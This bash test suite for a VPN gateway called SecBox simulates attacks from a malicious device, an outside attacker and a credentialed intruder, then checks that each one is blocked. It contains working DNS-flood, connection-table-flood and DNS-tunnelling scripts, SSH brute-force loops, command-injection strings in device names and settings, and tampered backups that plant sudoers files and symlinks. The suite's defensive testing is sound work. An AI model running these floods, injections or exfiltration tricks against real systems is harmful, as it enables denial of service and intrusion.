#!/usr/bin/env bash
# Attack simulation suite for SecBox (needs vpn-harness.sh up; run via run-attacks.sh).
# Plays three attackers against the live gateway and checks each attack is stopped:
#   A. a compromised / malicious VPN device (testa)
#   B. an outside attacker on the internet side (namespace sbx-atk, untrusted IP)
#   C. an intruder who got the admin's login, or a poisoned supply chain
# Every attack is harmless and reverted: test traffic goes to TEST-NET / our own server,
# floods are small, crafted files are removed, bans are lifted.
set -uo pipefail
. /etc/secbox/secbox.env
PASS=0; FAIL=0; FAILED=()
A="ip netns exec sbx-testa"; B="ip netns exec sbx-testb"; X="ip netns exec sbx-atk"
GW4="${WG_NET4_PREFIX}.1"
# Test devices get the next free addresses (real devices may hold .2/.3), so look them up.
# A wrong TA would make fwd_udp's conntrack check vacuous (always "not forwarded").
dev_ip() { grep -m1 '^Address' "/etc/secbox/clients/$1.conf" | grep -oE '[0-9]+(\.[0-9]+){3}'; }
TA=$(dev_ip testa); TB=$(dev_ip testb)
[[ -n $TA && -n $TB ]] || { echo "cannot find testa/testb addresses"; exit 1; }
ok()   { PASS=$((PASS+1)); printf '  [PASS] %s\n' "$1"; }
bad()  { FAIL=$((FAIL+1)); FAILED+=("$1"); printf '  [FAIL] %s   (%s)\n' "$1" "${2:-}"; }
t()    { local name=$1; shift; if "$@" >/dev/null 2>&1; then ok "$name"; else bad "$name" "expected success"; fi; }
tn()   { local name=$1; shift; if "$@" >/dev/null 2>&1; then bad "$name" "attack WORKED"; else ok "$name"; fi; }
rcode(){ $1 dig +time=3 +tries=1 "${@:3}" "$2" A 2>/dev/null | grep -o 'status: [A-Z]*' | cut -d' ' -f2; }
answers(){ $1 dig +time=3 +tries=1 +short "$2" A 2>/dev/null | grep -E '^[0-9.]+$'; }
harness_rule() { nft list chain inet secbox input | grep -q secbox-test-harness ||
  nft insert rule inet secbox input iifname '{ "vtestah", "vtestbh" }' udp dport "$WG_PORT" accept comment '"secbox-test-harness"'; }
https_ok() { $1 curl -sS -o /dev/null --max-time 8 "$2"; }
tcp_open() { $1 timeout "${4:-3}" bash -c "exec 3<>/dev/tcp/$2/$3" 2>/dev/null; }
# did the gateway forward a UDP packet from testa? (dropped packets never become confirmed conntrack entries)
fwd_udp() { conntrack -D -s "$TA" -d "$1" >/dev/null 2>&1; $A timeout 2 bash -c "echo x > /dev/udp/$1/$2" 2>/dev/null; sleep 1
  conntrack -L -s "$TA" -d "$1" 2>/dev/null | grep -q "dport=$2"; }
udp_dns() { $1 dig +time=2 +tries=1 -p "$3" @"$2" example.com A 2>/dev/null | grep -q 'status: NOERROR'; }

echo "== A1. Malicious device: address spoofing inside the tunnel"
$A ip addr add "$TB/32" dev wg0 2>/dev/null
tn "testa pretending to be testb (source $TB) gets no internet"  $A curl -s --max-time 5 --interface "$TB" https://api.ipify.org
tn "testa pretending to be testb cannot reach the gateway"       $A ping -c2 -W1 -I "$TB" "$GW4"
$A ip addr del "$TB/32" dev wg0 2>/dev/null
$A ip addr add 203.0.113.66/32 dev wg0 2>/dev/null
tn "testa spoofing an outside address (203.0.113.66) gets nowhere" $A curl -s --max-time 5 --interface 203.0.113.66 https://api.ipify.org
$A ip addr del 203.0.113.66/32 dev wg0 2>/dev/null

echo "== A2. Malicious device: port scan of the gateway"
open=""
for p in 21 22 23 25 53 80 110 143 443 445 853 1194 3000 3306 5432 6379 8080 8443 8953 9090 9100 10000; do
  tcp_open "$A" "$GW4" $p 2 && open+="$p "
done
[[ $open == "22 53 " ]] && ok "only SSH and DNS answer on the VPN side (scan found: ${open% })" || bad "VPN-side port scan" "open: ${open:-none}"
open=""
for p in 22 53 80 443 8080 8953; do tcp_open "$A" "$SERVER_ENDPOINT" $p 2 && open+="$p "; done
[[ -z $open || $open == "22 " ]] && ok "gateway public IP from inside the VPN exposes nothing extra (${open:-nothing})" || bad "hairpin scan" "open: $open"
tn "unbound remote-control (8953) unreachable"                    tcp_open "$A" "$GW4" 8953

echo "== A3. Malicious device: DNS filter bypass tricks"
tn "DNS on alternate port 5353 to OpenDNS"                        udp_dns "$A" 208.67.222.222 5353
tn "DNS on alternate port 9953 to Quad9"                          udp_dns "$A" 9.9.9.9 9953
tn "DNS on alternate port 443/udp to OpenDNS"                     udp_dns "$A" 208.67.222.222 443
tn "DNS-over-QUIC (udp 853) to AdGuard"                           fwd_udp 94.140.14.14 853
tn "HTTP/3 DNS-over-HTTPS (udp 443) to Cloudflare"                fwd_udp 1.1.1.1 443
tn "plain DNS to Google over IPv6"                                $A dig +time=2 +tries=1 @2001:4860:4860::8888 example.com
tn "DNS-over-HTTPS to Cloudflare over IPv6"                       https_ok "$A" "https://[2606:4700:4700::1111]/dns-query?name=x.com"
tn "DNS-over-HTTPS to Quad9 by IP"                                https_ok "$A" "https://9.9.9.9/dns-query?name=x.com"
tn "DNS-over-HTTPS to AdGuard by hostname"                        https_ok "$A" "https://dns.adguard-dns.com/dns-query?name=x.com"
# What browsers really do: look up the provider's NAME and use whatever address it returns.
# 2026-12-09 a PC bypassed SecBox this way (cloudflare-dns.com -> 104.16.248.249, which
# was not on the fixed address list).
for d in cloudflare-dns.com mozilla.cloudflare-dns.com chrome.cloudflare-dns.com dns.quad9.net doh.opendns.com dns.nextdns.io; do
  [[ $(rcode "$A" "$d") == NXDOMAIN ]] && ok "DoH provider name refused by SecBox DNS ($d)" || bad "DoH name refused ($d)" "got $(rcode "$A" "$d")"
done
tn "browser DoH by hostname (cloudflare-dns.com)"                 https_ok "$A" "https://cloudflare-dns.com/dns-query?name=x.com"
DOHL=/var/lib/secbox/doh/learned4
n=$(grep -c . "$DOHL" 2>/dev/null || echo 0)
(( n >= 20 )) && ok "provider addresses learned by doh-refresh ($n IPv4)" || bad "DoH addresses learned" "only $n in $DOHL"
# Skip SecBox DNS entirely: connect to every learned provider address on 443 (DoH) and 853 (DoT).
leaked=$(while read -r ip; do echo "$ip 443"; echo "$ip 853"; done <"$DOHL" |
  xargs -P 24 -n 2 sh -c 'ip netns exec sbx-testa timeout 3 bash -c "exec 3<>/dev/tcp/$0/$1" 2>/dev/null && echo "$0:$1"' | paste -sd' ')
[[ -z $leaked ]] && ok "no learned DoH/DoT provider address reachable from a device ($n addresses x 2 ports)" || bad "learned DoH addresses blocked" "reachable: $leaked"
cf=$(grep -v : /var/lib/secbox/doh/hosts/cloudflare-dns.com 2>/dev/null | head -1)
dohq() { $1 curl -sS -o /dev/null --max-time 6 -H 'accept: application/dns-json' --resolve "cloudflare-dns.com:443:$2" "https://cloudflare-dns.com/dns-query?name=example.com&type=A"; }
t  "control: the same DoH request works from the server itself ($cf)"   dohq "" "$cf"
tn "browser DoH straight to cloudflare-dns.com's address ($cf)"   dohq "$A" "$cf"
[[ $(rcode "$A" example.com) == NOERROR ]] && ok "after DoH fails, the device falls back to SecBox DNS" || bad "fallback to SecBox DNS"
rm -f /var/lib/secbox/traffic/testa.bypass-blocked
secbox flowguard >/dev/null 2>&1
grep -q "testa: dns bypass: tried to use encrypted DNS" /var/lib/secbox/traffic/anomalies.log \
  && ok "blocked DoH attempts detected and alerted (device named)" || bad "DoH bypass attempt alerted" "no 'dns bypass' line for testa"

echo "== A4. Malicious website: DNS rebinding toward local/private addresses"
r=$(answers "$A" localtest.me);       [[ -z $r ]] && ok "name resolving to 127.0.0.1 is stripped (localtest.me)"   || bad "rebinding to loopback stripped" "got $r"
r=$(answers "$A" 10.0.0.1.nip.io);    [[ -z $r ]] && ok "name resolving to 10.0.0.1 is stripped"                  || bad "rebinding to 10/8 stripped" "got $r"
r=$(answers "$A" 192.168.1.1.nip.io); [[ -z $r ]] && ok "name resolving to 192.168.1.1 is stripped"               || bad "rebinding to 192.168/16 stripped" "got $r"
r=$(answers "$A" 0.0.0.0.nip.io);     [[ -z $r ]] && ok "name resolving to 0.0.0.0 is stripped ('0.0.0.0-day')"   || bad "rebinding to 0.0.0.0 stripped" "got $r"
r=$(answers "$A" 10.66.66.1.nip.io);  [[ -z $r ]] && ok "name resolving to the gateway's VPN IP is stripped"       || bad "rebinding to gateway stripped" "got $r"

echo "== A5. Malicious device: reaching things it must not"
tn "cloud metadata over HTTPS (169.254.169.254:443)"              tcp_open "$A" 169.254.169.254 443
tn "cloud metadata over IPv6 (fd00:ec2::254)"                     $A curl -s --max-time 4 "http://[fd00:ec2::254]/"
tn "multicast traffic forwarded (239.255.255.250 SSDP)"           fwd_udp 239.255.255.250 1900
tn "reserved range forwarded (240.0.0.1)"                         fwd_udp 240.0.0.1 9
tn "SMTP spam over IPv6 (port 25)"                                $A timeout 5 bash -c 'exec 3<>/dev/tcp/2a00:1450:400c:c0c::1a/25'

echo "== A6. Malicious device: denial of service against the gateway and other devices"
# DNS flood (answered locally from the blocklist, so no upstream load)
sent_ok=$($A python3 - "$GW4" <<'PY'
import socket, sys, time, os
gw = sys.argv[1]
q = lambda i: i.to_bytes(2,'big') + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + b'\x0bdoubleclick\x03net\x00\x00\x01\x00\x01'
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.setblocking(False)
N = 4000; got = 0; t0 = time.time()
for i in range(N):
    try: s.sendto(q(i % 65536), (gw, 53))
    except BlockingIOError: time.sleep(0.001)
    try:
        while True: s.recv(512); got += 1
    except BlockingIOError: pass
end = time.time() + 2
while time.time() < end:
    try: s.recv(512); got += 1
    except BlockingIOError: time.sleep(0.01)
print(got)
PY
)
(( ${sent_ok:-4000} < 2000 )) && ok "DNS flood from one device is rate-limited (${sent_ok}/4000 answered)" || bad "DNS flood rate-limited" "${sent_ok}/4000 answered"
[[ $(rcode "$B" github.com) == NOERROR ]] && ok "other devices still resolve during/after the flood" || bad "testb DNS during flood"
# connection-table exhaustion: 8000 UDP "connections" to TEST-NET-2 (black-holed on the internet)
conntrack -D -s "$TA" >/dev/null 2>&1
$A python3 - <<'PY'
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
for p in range(8000):
    try: s.sendto(b'x', ('198.51.100.7', 20000 + p))
    except OSError: pass
PY
sleep 2
cnt=$(conntrack -L -s "$TA" 2>/dev/null | wc -l)
lim=${CT_LIMIT_PER_DEVICE:-4096}
(( cnt <= lim + 100 )) && ok "one device cannot fill the connection table ($cnt entries, limit $lim)" || bad "per-device connection limit" "$cnt conntrack entries from testa (table max $(sysctl -n net.netfilter.nf_conntrack_max))"
t  "other devices still browse during the connection flood"      https_ok "$B" https://github.com
conntrack -D -s "$TA" >/dev/null 2>&1
# SSH: brute force / slot exhaustion from a VPN device (VPN range is exempt from fail2ban)
n=0; for i in $(seq 12); do tcp_open "$A" "$GW4" 22 1 && n=$((n+1)); done
(( n <= 7 )) && ok "SSH connection burst from a VPN device is rate-limited ($n/12 got through)" || bad "SSH rate limit on VPN side" "$n/12 connections accepted"
$A python3 - "$GW4" <<'PY' &
import socket, sys, time
socks = []
for i in range(12):
    try:
        s = socket.create_connection((sys.argv[1], 22), timeout=2); socks.append(s)
    except OSError: pass
time.sleep(12)
PY
hold=$!; sleep 4
held=$(ss -Htn state established "( sport = :22 )" dst "$TA" | wc -l)
(( held <= 3 )) && ok "one device can hold at most 3 pre-login SSH slots ($held)" || bad "per-source SSH slot limit" "testa holds $held unauthenticated SSH sessions (sshd allows 10 total)"
t  "admin can still reach SSH while a device hogs it"             timeout 5 bash -c 'exec 3<>/dev/tcp/127.0.0.1/22; head -c4 <&3 | grep -q SSH'
kill $hold 2>/dev/null; wait $hold 2>/dev/null
conntrack -D -s "$TA" >/dev/null 2>&1; sleep 61   # let the per-minute SSH limiter forget testa
harness_rule

echo "== A7. Malicious device: DNS tunnelling (data exfiltration hidden in lookups)"
tag="sbxtun$RANDOM"
$A python3 - "$GW4" "$tag" <<'PY'
import socket, sys, os, binascii, time
gw, tag = sys.argv[1], sys.argv[2]
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.3)
for i in range(180):
    lab = binascii.hexlify(os.urandom(24)).decode()          # 48 chars of "stolen data"
    name = f"{lab}.{i}.{tag}.example.com"
    qn = b''.join(bytes([len(p)]) + p.encode() for p in name.split('.')) + b'\0'
    s.sendto(i.to_bytes(2,'big') + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + qn + b'\x00\x10\x00\x01', (gw, 53))
    try: s.recv(512)
    except OSError: pass
    time.sleep(0.03)
PY
sleep 2
out=$(secbox flowguard 2>&1; grep -h "dns tunnel" "/var/lib/secbox/traffic/anomalies.log" 2>/dev/null | tail -3)
[[ $out == *testa*example.com* ]] && ok "DNS tunnelling from testa detected and alerted" || bad "DNS tunnelling detected" "no alert"
if [[ $AUTO_QUARANTINE == yes ]]; then
  t  "auto-quarantine cut testa off"                                grep -qE '^QUARANTINE=.*\btesta\b' /etc/secbox/secbox.env
  tn "auto-quarantined testa has no internet"                       https_ok "$A" https://github.com
  secbox release testa >/dev/null 2>&1
fi
harness_rule

echo "== B1. Outside attacker: SSH brute force from the internet"
ip netns del sbx-atk 2>/dev/null; ip link del vatkh 2>/dev/null
ip netns add sbx-atk; ip link add vatkh type veth peer name vatkc; ip link set vatkc netns sbx-atk
ip addr add 198.18.9.1/30 dev vatkh; ip link set vatkh up
$X ip addr add 198.18.9.2/30 dev vatkc; $X ip link set vatkc up; $X ip link set lo up
nft insert rule inet secbox input iifname "vatkh" tcp dport 22 accept comment '"secbox-test-attacker"'
t  "attacker can reach SSH before attacking (control)"            tcp_open "$X" 198.18.9.1 22 3
for u in admin root oracle test ubuntu; do
  $X ssh -o BatchMode=yes -o ConnectTimeout=4 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$u@198.18.9.1" true >/dev/null 2>&1
done
banned=no; for i in $(seq 15); do fail2ban-client status sshd 2>/dev/null | grep -q 198.18.9.2 && { banned=yes; break; }; sleep 1; done
[[ $banned == yes ]] && ok "fail2ban bans the brute-forcing address" || bad "fail2ban ban" "198.18.9.2 not banned"
tn "banned attacker can no longer connect"                        tcp_open "$X" 198.18.9.1 22 3
fail2ban-client set sshd unbanip 198.18.9.2 >/dev/null 2>&1; fail2ban-client set recidive unbanip 198.18.9.2 >/dev/null 2>&1
ip netns del sbx-atk; ip link del vatkh 2>/dev/null
secbox firewall --quiet; harness_rule
exposed=$(ss -Htuln | awk '{print $5}' | grep -vE '^(127\.|\[::1\]|10\.66\.66\.1:|\[fd42:42:42::1\]:)' | grep -vE ":($WG_PORT|$SSH_PORT)$" | sort -u | tr '\n' ' ')
[[ -z $exposed ]] && ok "only the VPN port and SSH listen on the internet" || bad "internet-facing listeners" "$exposed"

echo "== C1. Intruder with the admin's login (not yet root)"
tn "admin cannot read the backup key without sudo"               sudo -u "$ADMIN_USER" cat /etc/secbox/backup.key
tn "admin cannot read the VPN server key without sudo"           sudo -u "$ADMIN_USER" sh -c 'cat /etc/wireguard/*.key /etc/wireguard/wg0.conf'
tn "admin cannot read device configs without sudo"               sudo -u "$ADMIN_USER" sh -c 'cat /etc/secbox/clients/*.conf'
tn "sudo needs a password (stolen SSH session alone is not root)" sh -c "sudo -l -U $ADMIN_USER | grep -q NOPASSWD"
tn "unprivileged user namespaces (container escape primitive)"   sudo -u "$ADMIN_USER" unshare -Ur true
[[ $(sysctl -n fs.suid_dumpable) == 0 ]] && ok "SUID programs never dump memory to disk (suid_dumpable=0)" || bad "suid_dumpable" "is $(sysctl -n fs.suid_dumpable)"
ww=$(find /etc /usr /boot /var/lib/secbox /opt -xdev \( -type f -o -type d \) -perm -0002 ! -perm -1000 2>/dev/null | head -5)
[[ -z $ww ]] && ok "no world-writable system files or directories" || bad "world-writable files" "$ww"
tn "command injection through a device name"                     secbox add 'x;touch /tmp/sbx-pwn' --quiet
tn "command injection through a blocked domain"                  secbox block 'a.com$(touch /tmp/sbx-pwn)'
tn "config injection through a setting"                          secbox set UPLOAD_ALERT_MB '600";touch /tmp/sbx-pwn;"'
[[ ! -e /tmp/sbx-pwn ]] && ok "no injected command ran" || { bad "no injected command ran" "/tmp/sbx-pwn exists"; rm -f /tmp/sbx-pwn; }

echo "== C2. Intruder turns protections off"
for s in unbound fail2ban secbox-ips; do
  systemctl is-enabled --quiet "$s" 2>/dev/null || continue
  systemctl stop "$s"
  secbox health >/dev/null 2>&1
  t "stopped $s is restarted by the health check"              systemctl is-active --quiet "$s"
done
systemctl stop secbox-health.timer; harness_rule
t  "VPN works again after the repairs"                           https_ok "$A" https://github.com

echo "== C3. Poisoned supply chain"
cp -p /etc/secbox/blocklist-custom.txt /tmp/sbx-bl.bak 2>/dev/null || : >/tmp/sbx-bl.bak
ntfy_host=$(sed -E 's#^[a-z]+://##; s#[/:].*##' <<<"${NTFY_SERVER:-ntfy.sh}")
printf '%s\n' security.ubuntu.com archive.ubuntu.com "$ntfy_host" dns.quad9.net >>/etc/secbox/blocklist-custom.txt
secbox blocklist-update --quiet >/dev/null 2>&1
t  "poisoned blocklist cannot block security updates (security.ubuntu.com)" getent hosts security.ubuntu.com
t  "poisoned blocklist cannot block phone alerts ($ntfy_host)"   getent hosts "$ntfy_host"
cp -p /tmp/sbx-bl.bak /etc/secbox/blocklist-custom.txt; rm -f /tmp/sbx-bl.bak
secbox blocklist-update --quiet >/dev/null 2>&1; harness_rule
evil=$(mktemp -d); mkdir -p "$evil/etc/sudoers.d"; echo '# sbx-test' >"$evil/etc/sudoers.d/sbx-evil"
tar -C "$evil" -czf "$evil/b.tgz" etc
gpg --batch --quiet --yes --pinentry-mode loopback --passphrase-file /etc/secbox/backup.key -c -o "$evil/e1.gpg" "$evil/b.tgz"
out=$(secbox restore "$evil/e1.gpg" --yes 2>&1 || true)
[[ ! -e /etc/sudoers.d/sbx-evil ]] && ok "tampered backup cannot drop files outside SecBox's own settings (sudoers.d)" \
  || { bad "restore limited to SecBox paths" "wrote /etc/sudoers.d/sbx-evil"; rm -f /etc/sudoers.d/sbx-evil; }
rm -rf "${evil:?}/etc"; mkdir -p "$evil/etc/secbox"; ln -s /root "$evil/etc/secbox/sbx-link"
tar -C "$evil" -czf "$evil/b.tgz" etc
gpg --batch --quiet --yes --pinentry-mode loopback --passphrase-file /etc/secbox/backup.key -c -o "$evil/e2.gpg" "$evil/b.tgz"
out=$(secbox restore "$evil/e2.gpg" --yes 2>&1 || true)
[[ ! -L /etc/secbox/sbx-link ]] && ok "tampered backup cannot plant symlinks" || { bad "restore refuses symlinks" "planted /etc/secbox/sbx-link"; rm -f /etc/secbox/sbx-link; }
rm -rf "$evil"; harness_rule

echo "== A8. Revoked device"
secbox remove testb --yes >/dev/null 2>&1; harness_rule
tn "a removed device loses access immediately"                    https_ok "$B" https://github.com
t  "remaining device unaffected"                                  https_ok "$A" https://github.com

echo
echo "RESULT: $PASS passed, $FAIL failed"
for f in "${FAILED[@]}"; do echo "  - $f"; done
(( FAIL == 0 ))
